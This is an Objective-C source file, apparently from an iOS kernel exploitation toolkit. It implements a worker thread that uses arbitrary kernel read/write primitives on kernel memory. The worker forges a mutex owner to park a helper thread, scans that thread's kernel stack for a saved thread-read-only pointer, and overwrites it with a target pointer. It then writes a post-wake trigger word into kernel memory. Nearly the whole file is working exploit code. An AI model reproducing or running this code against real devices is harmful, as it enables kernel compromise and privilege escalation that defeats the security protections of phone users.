#import "duo_worker_io.h"
#import "duo_milestone.h"
#import "layout.h"
#import "krw_private.h"

#import <limits.h>
#import <mach/arm/thread_status.h>
#import <mach/exception_types.h>
#import <pthread.h>
#import <stddef.h>
#import <string.h>
#import <time.h>
#import <unistd.h>

static NSString *const RCDuoWorkerIOErrorDomain =
    @"com.0xjohnny.krw.duo-worker-io";
static const uint64_t kDuoWorkerTagMask = UINT64_C(0x0f00000000000000);

_Static_assert(sizeof(RCDuoTROPostWakePlan) == 64,
               "unexpected TRO post-wake plan size");
_Static_assert(sizeof(RCDuoTROPlan) == 128, "unexpected TRO plan size");
_Static_assert(sizeof(RCDuoTROResult) == 48, "unexpected TRO result size");

typedef NS_ENUM(uint32_t, RCIOPhase) {
    RCIOPhaseIdle,
    RCIOPhaseOwnerReady,
    RCIOPhaseInitialReady,
    RCIOPhaseTriggerReady,
    RCIOPhaseRestoreReady,
};

typedef NS_ENUM(uint32_t, RCIOCommand) {
    RCIOCommandNone,
    RCIOCommandStart,
    RCIOCommandTrigger,
    RCIOCommandRestore,
};

/* One in-process worker session. The controller owns this allocation from
 * Connect through Close. The autonomous thread owns plan execution. lock
 * protects every phase, command, status, and result for that complete
 * lifetime. All timeout values below are milliseconds. */
typedef struct {
    pthread_mutex_t lock;
    pthread_cond_t changed;
    pthread_t thread;
    BOOL threadCreated;
    BOOL workerDone;
    RCIOPhase phase;
    RCIOCommand command;
    int status;
    RCDuoTROPlan plan;
    RCDuoTROResult result;
} RCIOState;

static void *RCIOWorkerTROScript(void *rawState);

static NSError *RCIOError(NSInteger code, NSString *message)
{
    return [NSError errorWithDomain:RCDuoWorkerIOErrorDomain code:code
        userInfo:@{NSLocalizedDescriptionKey: message}];
}

static struct timespec RCIODeadline(uint32_t timeoutMs)
{
    struct timespec deadline = {0};
    clock_gettime(CLOCK_REALTIME, &deadline);
    deadline.tv_sec += timeoutMs / 1000;
    deadline.tv_nsec += (long)(timeoutMs % 1000) * 1000000L;
    if (deadline.tv_nsec >= 1000000000L) {
        deadline.tv_sec++;
        deadline.tv_nsec -= 1000000000L;
    }
    return deadline;
}

static BOOL RCIOWaitForPhase(
    RCIOState *state, RCIOPhase phase, uint32_t timeoutMs)
{
    struct timespec deadline = RCIODeadline(timeoutMs);
    pthread_mutex_lock(&state->lock);
    while (state->phase < phase && !state->workerDone) {
        if (pthread_cond_timedwait(
                &state->changed, &state->lock, &deadline) != 0) break;
    }
    BOOL ready = state->phase >= phase;
    pthread_mutex_unlock(&state->lock);
    return ready;
}

static RCIOCommand RCIOWaitForCommand(RCIOState *state, uint32_t timeoutMs)
{
    struct timespec deadline = RCIODeadline(timeoutMs);
    pthread_mutex_lock(&state->lock);
    while (state->command == RCIOCommandNone && !state->workerDone) {
        if (pthread_cond_timedwait(
                &state->changed, &state->lock, &deadline) != 0) break;
    }
    RCIOCommand command = state->command;
    state->command = RCIOCommandNone;
    pthread_mutex_unlock(&state->lock);
    return command;
}

static BOOL RCIOSendCommand(
    RCIOState *state, RCIOPhase phase, RCIOCommand command)
{
    pthread_mutex_lock(&state->lock);
    BOOL accepted = state->phase == phase && !state->workerDone &&
        state->command == RCIOCommandNone;
    if (accepted) {
        state->command = command;
        pthread_cond_broadcast(&state->changed);
    }
    pthread_mutex_unlock(&state->lock);
    return accepted;
}

static void RCIOPublish(RCIOState *state, RCIOPhase phase, int status,
                        const RCDuoTROResult *result)
{
    pthread_mutex_lock(&state->lock);
    state->phase = phase;
    state->status = status;
    if (result) state->result = *result;
    pthread_cond_broadcast(&state->changed);
    pthread_mutex_unlock(&state->lock);
}

static void RCIOMarkDone(RCIOState *state)
{
    pthread_mutex_lock(&state->lock);
    state->workerDone = YES;
    pthread_cond_broadcast(&state->changed);
    pthread_mutex_unlock(&state->lock);
}

static void RCIOSnapshot(
    RCIOState *state, int *status, RCDuoTROResult *result, BOOL *done)
{
    pthread_mutex_lock(&state->lock);
    if (status) *status = state->status;
    if (result) *result = state->result;
    if (done) *done = state->workerDone;
    pthread_mutex_unlock(&state->lock);
}

static BOOL RCIOStatus(int status, NSError **error, NSString *operation)
{
    if (status == KRWStatusOK) return YES;
    if (error) *error = RCIOError(status, [NSString stringWithFormat:
        @"%@ failed: %@", operation,
        krw_last_error().length ? krw_last_error() : @"unknown error"]);
    return NO;
}

BOOL RCDuoWorkerIOConnect(RCDuoWorkerIO *io, NSError **error)
{
    if (!io || io->state || !krw_duo_remotecall_milestone_is_supported() ||
        !krw_is_ready()) {
        if (error) *error = RCIOError(4, @"Duo KRW layout is not ready");
        return NO;
    }
    RCIOState *state = calloc(1, sizeof(*state));
    if (!state || pthread_mutex_init(&state->lock, NULL) != 0 ||
        pthread_cond_init(&state->changed, NULL) != 0) {
        free(state);
        if (error) *error = RCIOError(5, @"worker state allocation failed");
        return NO;
    }
    state->status = KRWStatusInvalidArgument;
    KRWInfo info = krw_info();
    *io = (RCDuoWorkerIO){
        .state = state,
        .slide = info.kernelSlide,
        .base = info.kernelBase,
    };
    return YES;
}

BOOL RCDuoWorkerIORead(RCDuoWorkerIO *io, uint64_t address,
                       void *output, size_t size, NSError **error)
{
    if (!io || !io->state || !output || !size) {
        if (error) *error = RCIOError(1, @"invalid worker read");
        return NO;
    }
    return RCIOStatus(krw_kreadbuf(address, output, size),
                      error, @"worker read");
}

BOOL RCDuoWorkerIOWrite64(RCDuoWorkerIO *io, uint64_t address,
                          uint64_t value, NSError **error)
{
    if (!io || !io->state || (address & 7)) {
        if (error) *error = RCIOError(1, @"invalid worker exact write");
        return NO;
    }
    return RCIOStatus(krw_kwrite64_exact(address, value),
                      error, @"worker exact write");
}

BOOL RCDuoWorkerIOQuiesce(RCDuoWorkerIO *io, NSError **error)
{
    if (!io || !io->state) {
        if (error) *error = RCIOError(1, @"worker is disconnected");
        return NO;
    }
    if (io->terminalScriptQuiesced) return YES;
    return RCIOStatus(krw_transport_quiesce(180000),
                      error, @"worker quiesce");
}

BOOL RCDuoWorkerIOTROBegin(RCDuoWorkerIO *io,
                           const RCDuoTROPlan *plan, NSError **error)
{
    RCIOState *state = io ? io->state : NULL;
    if (!state || io->pendingScript || io->postWakeScript || !plan ||
        plan->reserved || state->threadCreated) {
        if (error) *error = RCIOError(10, @"invalid TRO worker start");
        return NO;
    }
    state->plan = *plan;
    io->pendingScript = 1;
    int create = pthread_create(
        &state->thread, NULL, RCIOWorkerTROScript, state);
    if (create != 0) {
        io->pendingScript = 0;
        if (error) *error = RCIOError(10, [NSString stringWithFormat:
            @"TRO worker thread creation failed: %d", create]);
        return NO;
    }
    state->threadCreated = YES;
    if (!RCIOWaitForPhase(state, RCIOPhaseOwnerReady, 180000)) {
        if (error) *error = RCIOError(12,
            @"TRO worker did not publish the owner store");
        return NO;
    }
    int status = KRWStatusInvalidArgument;
    RCIOSnapshot(state, &status, NULL, NULL);
    if (status != KRWStatusOK) io->pendingScript = 0;
    return RCIOStatus(status, error, @"TRO owner store");
}

BOOL RCDuoWorkerIOTROFinish(RCDuoWorkerIO *io,
                            RCDuoTROResult *result, NSError **error)
{
    RCIOState *state = io ? io->state : NULL;
    if (!state || !io->pendingScript || !result ||
        !RCIOSendCommand(
            state, RCIOPhaseOwnerReady, RCIOCommandStart) ||
        !RCIOWaitForPhase(state, RCIOPhaseInitialReady, 180000)) {
        if (error) *error = RCIOError(13,
            @"TRO worker did not complete the stack handoff");
        return NO;
    }
    int status = KRWStatusPrimitiveFailed;
    RCIOSnapshot(state, &status, result, NULL);
    io->pendingScript = 0;
    io->postWakeScript =
        (result->flags & RCDuoTROResultPostWakeArmed) != 0;
    io->terminalScriptQuiesced = !io->postWakeScript &&
        (result->flags & RCDuoTROResultQuiesced) != 0;
    if (status != KRWStatusOK && error) {
        *error = RCIOError(14, [NSString stringWithFormat:
            @"TRO worker failed at phase %u", result->phase]);
    }
    return status == KRWStatusOK;
}

BOOL RCDuoWorkerIOTROTrigger(RCDuoWorkerIO *io, NSError **error)
{
    RCIOState *state = io ? io->state : NULL;
    if (!state || !io->postWakeScript || io->postWakeTriggered ||
        !RCIOSendCommand(
            state, RCIOPhaseInitialReady, RCIOCommandTrigger) ||
        !RCIOWaitForPhase(state, RCIOPhaseTriggerReady, 180000)) {
        if (error) *error = RCIOError(18,
            @"post-wake trigger did not complete");
        return NO;
    }
    int status = KRWStatusPrimitiveFailed;
    RCDuoTROResult result = {0};
    RCIOSnapshot(state, &status, &result, NULL);
    BOOL passed = status == KRWStatusOK && result.phase == 8 &&
        (result.flags & (RCDuoTROResultTriggered |
                         RCDuoTROResultQuiesced)) ==
        (RCDuoTROResultTriggered | RCDuoTROResultQuiesced);
    // The worker consumed the Trigger command even if the kernel write failed.
    // Cleanup must therefore send Restore from the TriggerReady phase.
    io->postWakeTriggered = 1;
    if (!passed && error) {
        *error = RCIOError(19, @"post-wake trigger failed");
    }
    return passed;
}

BOOL RCDuoWorkerIOTRORestore(RCDuoWorkerIO *io, NSError **error)
{
    RCIOState *state = io ? io->state : NULL;
    if (!state || !io->postWakeScript ||
        !RCIOSendCommand(state,
            io->postWakeTriggered ? RCIOPhaseTriggerReady :
                                    RCIOPhaseInitialReady,
            RCIOCommandRestore) ||
        !RCIOWaitForPhase(state, RCIOPhaseRestoreReady, 180000)) {
        if (error) *error = RCIOError(18,
            @"post-wake restore did not complete");
        return NO;
    }
    int status = KRWStatusPrimitiveFailed;
    RCDuoTROResult result = {0};
    RCIOSnapshot(state, &status, &result, NULL);
    BOOL passed = status == KRWStatusOK && result.phase == 9 &&
        (result.flags & (RCDuoTROResultRestored |
                         RCDuoTROResultQuiesced)) ==
        (RCDuoTROResultRestored | RCDuoTROResultQuiesced);
    if (passed) {
        io->terminalScriptQuiesced = 1;
        io->postWakeScript = 0;
        io->postWakeTriggered = 0;
    } else if (error) {
        *error = RCIOError(19, @"post-wake restore failed");
    }
    return passed;
}

void RCDuoWorkerIOClose(RCDuoWorkerIO *io)
{
    RCIOState *state = io ? io->state : NULL;
    if (!state) return;
    BOOL done = NO;
    RCIOSnapshot(state, NULL, NULL, &done);
    if (state->threadCreated && !done &&
        (io->pendingScript || io->postWakeScript)) {
        fprintf(stderr,
            "RC DUO WORKER_IO retained=1 reason=active-worker\n");
        return;
    }
    if (state->threadCreated) pthread_join(state->thread, NULL);
    pthread_cond_destroy(&state->changed);
    pthread_mutex_destroy(&state->lock);
    free(state);
    memset(io, 0, sizeof(*io));
}

static uint32_t RCIOKernelVABits(void) {
    const KRWDuoRemoteCallOffsets *o =
        KRWDuoRemoteCallOffsetsForCurrentTarget();
    return o ? o->kernel_va_bits : 0;
}

static uint64_t RCIOCanonicalize(uint64_t value) {
    uint32_t bits = RCIOKernelVABits();
    if (bits != 39 && bits != 42) return 0;
    uint64_t mask = (UINT64_C(1) << bits) - 1;
    uint64_t sign = UINT64_C(1) << (bits - 1);
    value &= mask;
    if (value & sign) value |= ~mask;
    return value;
}

static BOOL RCIOIsKernelPointer(uint64_t value) {
    uint32_t bits = RCIOKernelVABits();
    uint64_t canonical = RCIOCanonicalize(value);
    if (!canonical) return NO;
    uint64_t top = canonical >> 32;
    return bits == 39 ?
        top >= UINT64_C(0xffffffc0) && top <= UINT64_C(0xfffffff0) :
        top >= UINT64_C(0xfffffc00) && top <= UINT64_C(0xfffffeff);
}

static uint64_t RCIOPointerForAccess(uint64_t raw) {
    uint64_t canonical = RCIOCanonicalize(raw);
    return RCIOKernelVABits() == 42 ?
        (canonical & ~kDuoWorkerTagMask) | (raw & kDuoWorkerTagMask) :
        canonical;
}

static BOOL RCIOWorkerRead64(uint64_t address, uint64_t *value,
                             const char *phase) {
    fprintf(stderr,
        "RC DUO WORKER_IO script_read phase=%s address=0x%016llx state=begin\n",
        phase, address);
    int status = krw_kreadbuf(address, value, sizeof(*value));
    fprintf(stderr,
        "RC DUO WORKER_IO script_read phase=%s address=0x%016llx state=done status=%d value=0x%016llx\n",
        phase, address, status, status == KRWStatusOK ? *value : 0);
    return status == KRWStatusOK;
}

static BOOL RCIOWorkerFindTROStackSignature(uint64_t savedState,
                                            uint64_t kernelSP,
                                            uint64_t dummyTro,
                                            uint64_t masks,
                                            uint64_t *troSlot,
                                            uint64_t *maskSlot) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if (o->arm_kernel_saved_state_sp < 0x10) return NO;
    uint64_t rawFP = 0;
    if (!RCIOWorkerRead64(
            savedState + o->arm_kernel_saved_state_sp - 0x10,
            &rawFP, "saved-fp")) return NO;
    uint64_t fp = RCIOPointerForAccess(rawFP);
    for (unsigned frame = 0; frame < 16; ++frame) {
        if (!RCIOIsKernelPointer(fp) || fp <= kernelSP ||
            fp - kernelSP > 0x4000) break;
        uint64_t spill = fp - 0x48;
        uint64_t value = 0;
        if (!RCIOWorkerRead64(spill, &value, "frame-spill")) return NO;
        if (value == dummyTro) {
            uint64_t foundMask = 0;
            unsigned matches = 0;
            for (int32_t delta = -0x20; delta <= 0x20; delta += 8) {
                uint64_t address = spill + delta;
                if (address == spill) continue;
                uint64_t candidate = 0;
                if (!RCIOWorkerRead64(address, &candidate,
                                      "frame-mask")) return NO;
                if (candidate == masks) {
                    foundMask = address;
                    ++matches;
                }
            }
            if (matches != 1) return NO;
            *troSlot = spill;
            *maskSlot = foundMask;
            return YES;
        }
        uint64_t previous = 0;
        if (!RCIOWorkerRead64(fp, &previous, "previous-frame")) return NO;
        uint64_t next = RCIOPointerForAccess(previous);
        if (next <= fp) break;
        fp = next;
    }
    return NO;
}

static int RCIOWorkerRestorePostWake(
    const RCDuoTROPostWakePlan *postWake) {
    int finalStatus = KRWStatusOK;
    for (unsigned i = 0; i < 2; ++i) {
        int status = krw_kwrite64_exact(postWake->restoreAddress[i],
                                         postWake->restoreValue[i]);
        fprintf(stderr,
            "RC DUO WORKER_IO post_wake_restore index=%u address=0x%016llx value=0x%016llx status=%d\n",
            i, postWake->restoreAddress[i], postWake->restoreValue[i],
            status);
        if (status != KRWStatusOK && finalStatus == KRWStatusOK)
            finalStatus = status;
    }
    int quiesceStatus = krw_transport_quiesce(180000);
    fprintf(stderr,
        "RC DUO WORKER_IO post_wake_restore_quiesce status=%d\n",
        quiesceStatus);
    if (quiesceStatus != KRWStatusOK && finalStatus == KRWStatusOK)
        finalStatus = quiesceStatus;
    return finalStatus;
}

static int RCIOWorkerCompleteWord(uint64_t address, uint64_t value) {
    return krw_kwrite64_exact(address, value);
}

static void *RCIOWorkerTROScript(void *rawState) {
    RCIOState *state = rawState;
    RCDuoTROPlan plan = state->plan;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    BOOL hasPostWake = plan.postWake.triggerAddress != 0;
    BOOL postWakeValid = YES;
    if (hasPostWake) {
        postWakeValid = (plan.postWake.triggerAddress & 7) == 0 &&
            RCIOIsKernelPointer(plan.postWake.triggerAddress) &&
            plan.postWake.reserved[0] == 0 &&
            plan.postWake.reserved[1] == 0 &&
            (plan.behavior ==
                 (EXCEPTION_DEFAULT | MACH_EXCEPTION_CODES) ||
             plan.behavior ==
                 (EXCEPTION_STATE | MACH_EXCEPTION_CODES));
        for (unsigned i = 0; i < 2 && postWakeValid; ++i) {
            postWakeValid = plan.postWake.restoreAddress[i] != 0 &&
                (plan.postWake.restoreAddress[i] & 7) == 0 &&
                RCIOIsKernelPointer(plan.postWake.restoreAddress[i]);
        }
    } else {
        postWakeValid = plan.postWake.triggerValue == 0 &&
            plan.postWake.reserved[0] == 0 &&
            plan.postWake.reserved[1] == 0;
        for (unsigned i = 0; i < 2 && postWakeValid; ++i) {
            postWakeValid = plan.postWake.restoreAddress[i] == 0 &&
                plan.postWake.restoreValue[i] == 0;
        }
    }
    BOOL behaviorValid =
        (plan.behavior == (EXCEPTION_STATE | MACH_EXCEPTION_CODES) ||
         plan.behavior == (EXCEPTION_DEFAULT | MACH_EXCEPTION_CODES)) &&
        plan.flavor == ARM_THREAD_STATE64;
    BOOL valid = !plan.reserved && plan.ownerCtid > 0 &&
        plan.ownerCtid < UINT32_C(0x40000000) &&
        RCIOIsKernelPointer(plan.helperThread) &&
        RCIOIsKernelPointer(plan.dummyThread) &&
        RCIOIsKernelPointer(plan.dummyTro) &&
        RCIOIsKernelPointer(plan.targetTro) &&
        plan.dummyTro != plan.targetTro &&
        plan.dummyMutex == plan.dummyThread +
            o->thread_mutex_lck_mtx_data &&
        (plan.dummyMutex & 7) == 0 && plan.masks != 0 &&
        behaviorValid && postWakeValid;
    if (!valid) {
        fprintf(stderr, "RC DUO WORKER_IO script_plan=INVALID\n");
        RCIOPublish(state, RCIOPhaseOwnerReady,
                    KRWStatusInvalidArgument, NULL);
        RCIOMarkDone(state);
        return NULL;
    }
    fprintf(stderr,
        "RC DUO WORKER_IO script_plan=PASS helper=0x%016llx dummy=0x%016llx target_tro=0x%016llx mutex=0x%016llx behavior=0x%x flavor=%u post_wake=%d\n",
        plan.helperThread, plan.dummyThread, plan.targetTro,
        plan.dummyMutex, plan.behavior, plan.flavor, hasPostWake);
    int status = RCIOWorkerCompleteWord(
        plan.dummyMutex, plan.ownerCtid);
    fprintf(stderr,
        "RC DUO WORKER_IO script_owner status=%d mutex=0x%016llx owner=0x%x\n",
        status, plan.dummyMutex, plan.ownerCtid);
    RCIOPublish(state, RCIOPhaseOwnerReady, status, NULL);
    if (status != KRWStatusOK) {
        RCIOMarkDone(state);
        return NULL;
    }

    RCDuoTROResult result = {.phase = 1};
    // The controller resumes the helper after the owner store, then sends
    // Start. Waiting removes the race with a zero kernel-stack pointer.
    if (RCIOWaitForCommand(state, 30000) != RCIOCommandStart) {
        fprintf(stderr, "RC DUO WORKER_IO script_start=TIMEOUT\n");
        int restoreStatus = krw_kwrite64_exact(plan.dummyMutex, 0);
        int drainStatus = krw_transport_quiesce(180000);
        fprintf(stderr,
            "RC DUO WORKER_IO script_start_recovery restore=%d drain=%d\n",
            restoreStatus, drainStatus);
        if (drainStatus == KRWStatusOK)
            result.flags |= RCDuoTROResultQuiesced;
        RCIOPublish(state, RCIOPhaseInitialReady,
                    KRWStatusPrimitiveFailed, &result);
        RCIOMarkDone(state);
        return NULL;
    }

    // All following kernel I/O is initiated here, with no controller request.
    usleep(100000);
    uint64_t raw = 0, kstack = 0, savedSP = 0;
    uint64_t maskSlot = 0, mutexWord = 0;
    BOOL success = NO;
    uint32_t failurePhase = 0;
    for (unsigned attempt = 1; attempt <= 3; ++attempt) {
        result.phase = 2;
        if (RCIOWorkerRead64(plan.helperThread +
                o->thread_machine_kstackptr, &raw, "kstack")) {
            kstack = RCIOPointerForAccess(raw);
            if (RCIOIsKernelPointer(kstack) &&
                RCIOWorkerRead64(kstack + o->arm_kernel_saved_state_sp,
                    &savedSP, "saved-sp")) {
                result.kernelSP = RCIOPointerForAccess(savedSP);
                if (RCIOIsKernelPointer(result.kernelSP)) break;
            }
        }
        fprintf(stderr,
            "RC DUO WORKER_IO script_wait_helper attempt=%u raw=0x%016llx\n",
            attempt, raw);
        usleep(50000);
    }
    if (!RCIOIsKernelPointer(result.kernelSP)) goto release_mutex;
    result.phase = 3;
    if (!RCIOWorkerFindTROStackSignature(
            kstack, result.kernelSP, plan.dummyTro, plan.masks,
            &result.troSlot, &maskSlot) ||
        !RCIOWorkerRead64(result.troSlot, &result.savedTro,
                          "saved-tro") ||
        !RCIOWorkerRead64(maskSlot, &result.savedMask,
                          "saved-mask") ||
        result.savedTro != plan.dummyTro ||
        result.savedMask != plan.masks) {
        fprintf(stderr,
            "RC DUO WORKER_IO script_signature=FAIL tro=0x%016llx mask=0x%016llx expected_tro=0x%016llx expected_mask=0x%016llx\n",
            result.savedTro, result.savedMask, plan.dummyTro, plan.masks);
        goto release_mutex;
    }
    fprintf(stderr,
        "RC DUO WORKER_IO script_signature=PASS sp=0x%016llx slot=0x%016llx\n",
        result.kernelSP, result.troSlot);
    result.phase = 4;
    result.flags |= RCDuoTROResultRetargetAttempted;
    status = krw_kwrite64_exact(result.troSlot, plan.targetTro);
    fprintf(stderr,
        "RC DUO WORKER_IO script_retarget status=%d slot=0x%016llx\n",
        status, result.troSlot);
    if (status != KRWStatusOK) goto release_mutex;
    result.flags |= RCDuoTROResultRetargeted;

    /* The exact carrier already waits its hardware completion window.
     * Starting a new bulk-read model solely to verify this blocked stack slot
     * has wedged after a successful store. The
     * helper cannot consume X27 while its mutex still has our live owner; move
     * directly to Cyanide's ownerless handoff.  If either exact store were not
     * to land, the later helper/guard proof fails closed without dispatching a
     * target PC. */
    result.phase = 6;
    status = krw_kwrite64_exact(
        plan.dummyMutex, UINT64_C(0x0000000040000000));
    fprintf(stderr,
        "RC DUO WORKER_IO script_handoff status=%d mutex=0x%016llx post_store_readback=skipped\n",
        status, plan.dummyMutex);
    if (status != KRWStatusOK) goto complete;
    result.flags |= RCDuoTROResultOwnerless;
    result.phase = 7;
    status = krw_transport_quiesce(180000);
    fprintf(stderr,
        "RC DUO WORKER_IO script_quiesce status=%d\n", status);
    if (status == KRWStatusOK) result.flags |= RCDuoTROResultQuiesced;
    success = (result.flags & (RCDuoTROResultRetargeted |
                              RCDuoTROResultOwnerless |
                              RCDuoTROResultQuiesced)) ==
              (RCDuoTROResultRetargeted |
               RCDuoTROResultOwnerless |
               RCDuoTROResultQuiesced);
    goto complete;

    /* Recovery path for a failed stack signature or retarget store. */
release_mutex:
    // A failed stack signature still leaves the helper asleep behind the
    // forged owner. Release that lock whenever its complete parked state is
    // observed, so the controller can wake and join the owned helper.
    if (!(result.flags & RCDuoTROResultRetargeted))
        failurePhase = result.phase;
    result.phase = 5;
    for (unsigned attempt = 1; attempt <= 3; ++attempt) {
        if (RCIOWorkerRead64(plan.dummyMutex, &mutexWord,
                             "parked-mutex")) {
            uint32_t state = (uint32_t)mutexWord;
            uint32_t owner = state & UINT32_C(0x0fffffff);
            uint32_t flags = state & UINT32_C(0xf0000000);
            uint32_t tails = (uint32_t)(mutexWord >> 32);
            if (owner == plan.ownerCtid &&
                flags == UINT32_C(0x40000000) && tails == 0) break;
        }
        fprintf(stderr,
            "RC DUO WORKER_IO script_mutex_wait attempt=%u value=0x%016llx\n",
            attempt, mutexWord);
        usleep(20000);
    }
    if (((uint32_t)mutexWord & UINT32_C(0x0fffffff)) != plan.ownerCtid ||
        ((uint32_t)mutexWord & UINT32_C(0xf0000000)) !=
            UINT32_C(0x40000000) || (mutexWord >> 32) != 0) goto complete;
    result.phase = 6;
    status = krw_kwrite64_exact(
        plan.dummyMutex, UINT64_C(0x0000000040000000));
    fprintf(stderr,
        "RC DUO WORKER_IO script_handoff status=%d mutex=0x%016llx\n",
        status, plan.dummyMutex);
    if (status != KRWStatusOK) goto complete;
    // The waiter may consume the ownerless handoff before this read. Both the
    // published ownerless word and the resulting unlocked zero are safe.
    if (!RCIOWorkerRead64(plan.dummyMutex, &result.mutexReadback,
                          "handoff-readback") ||
        (result.mutexReadback != UINT64_C(0x0000000040000000) &&
         result.mutexReadback != 0))
        goto complete;
    result.flags |= RCDuoTROResultOwnerless;
    result.phase = 7;
    status = krw_transport_quiesce(180000);
    fprintf(stderr,
        "RC DUO WORKER_IO script_quiesce status=%d\n", status);
    if (status == KRWStatusOK) result.flags |= RCDuoTROResultQuiesced;
    success = (result.flags & (RCDuoTROResultRetargeted |
                              RCDuoTROResultOwnerless |
                              RCDuoTROResultQuiesced)) ==
              (RCDuoTROResultRetargeted |
               RCDuoTROResultOwnerless |
               RCDuoTROResultQuiesced);

complete:;
    if (!success && failurePhase) result.phase = failurePhase;
    int finalStatus = success ? KRWStatusOK : KRWStatusPrimitiveFailed;
    if (success && hasPostWake)
        result.flags |= RCDuoTROResultPostWakeArmed;
    fprintf(stderr,
        "RC DUO WORKER_IO script_result status=%d phase=%u flags=0x%x sp=0x%016llx slot=0x%016llx handoff=0x%016llx\n",
        finalStatus, result.phase, result.flags, result.kernelSP,
        result.troSlot, result.mutexReadback);
    RCIOPublish(state, RCIOPhaseInitialReady, finalStatus, &result);
    if (!success || !hasPostWake) {
        RCIOMarkDone(state);
        return NULL;
    }

    /* The target action is installed only after the controller wakes the
     * parked helper. Trigger sets the prevalidated AST word. A direct Restore
     * command skips that write and performs the same failure cleanup. */
    RCIOCommand command = RCIOWaitForCommand(state, 120000);
    if (command != RCIOCommandTrigger) {
        result.phase = 9;
        result.flags &= ~RCDuoTROResultQuiesced;
        finalStatus = RCIOWorkerRestorePostWake(&plan.postWake);
        if (finalStatus == KRWStatusOK) {
            result.flags |= RCDuoTROResultRestored |
                RCDuoTROResultQuiesced;
        }
        RCIOPublish(state, RCIOPhaseRestoreReady,
                    command == RCIOCommandRestore ?
                        finalStatus : KRWStatusPrimitiveFailed,
                    &result);
        RCIOMarkDone(state);
        return NULL;
    }

    result.phase = 8;
    result.flags &= ~RCDuoTROResultQuiesced;
    finalStatus = krw_kwrite64_exact_noreadback(
        plan.postWake.triggerAddress, plan.postWake.triggerValue);
    fprintf(stderr,
        "RC DUO WORKER_IO post_wake_trigger address=0x%016llx value=0x%016llx status=%d\n",
        plan.postWake.triggerAddress, plan.postWake.triggerValue,
        finalStatus);
    if (finalStatus == KRWStatusOK) {
        result.flags |= RCDuoTROResultTriggered;
        finalStatus = krw_transport_quiesce(180000);
        fprintf(stderr,
            "RC DUO WORKER_IO post_wake_trigger_quiesce status=%d\n",
            finalStatus);
        if (finalStatus == KRWStatusOK)
            result.flags |= RCDuoTROResultQuiesced;
    }
    RCIOPublish(state, RCIOPhaseTriggerReady, finalStatus, &result);

    command = RCIOWaitForCommand(state, 120000);
    result.phase = 9;
    result.flags &= ~RCDuoTROResultQuiesced;
    finalStatus = RCIOWorkerRestorePostWake(&plan.postWake);
    if (finalStatus == KRWStatusOK) {
        result.flags |= RCDuoTROResultRestored |
            RCDuoTROResultQuiesced;
    }
    RCIOPublish(state, RCIOPhaseRestoreReady,
                command == RCIOCommandRestore ?
                    finalStatus : KRWStatusPrimitiveFailed,
                &result);
    RCIOMarkDone(state);
    return NULL;
}
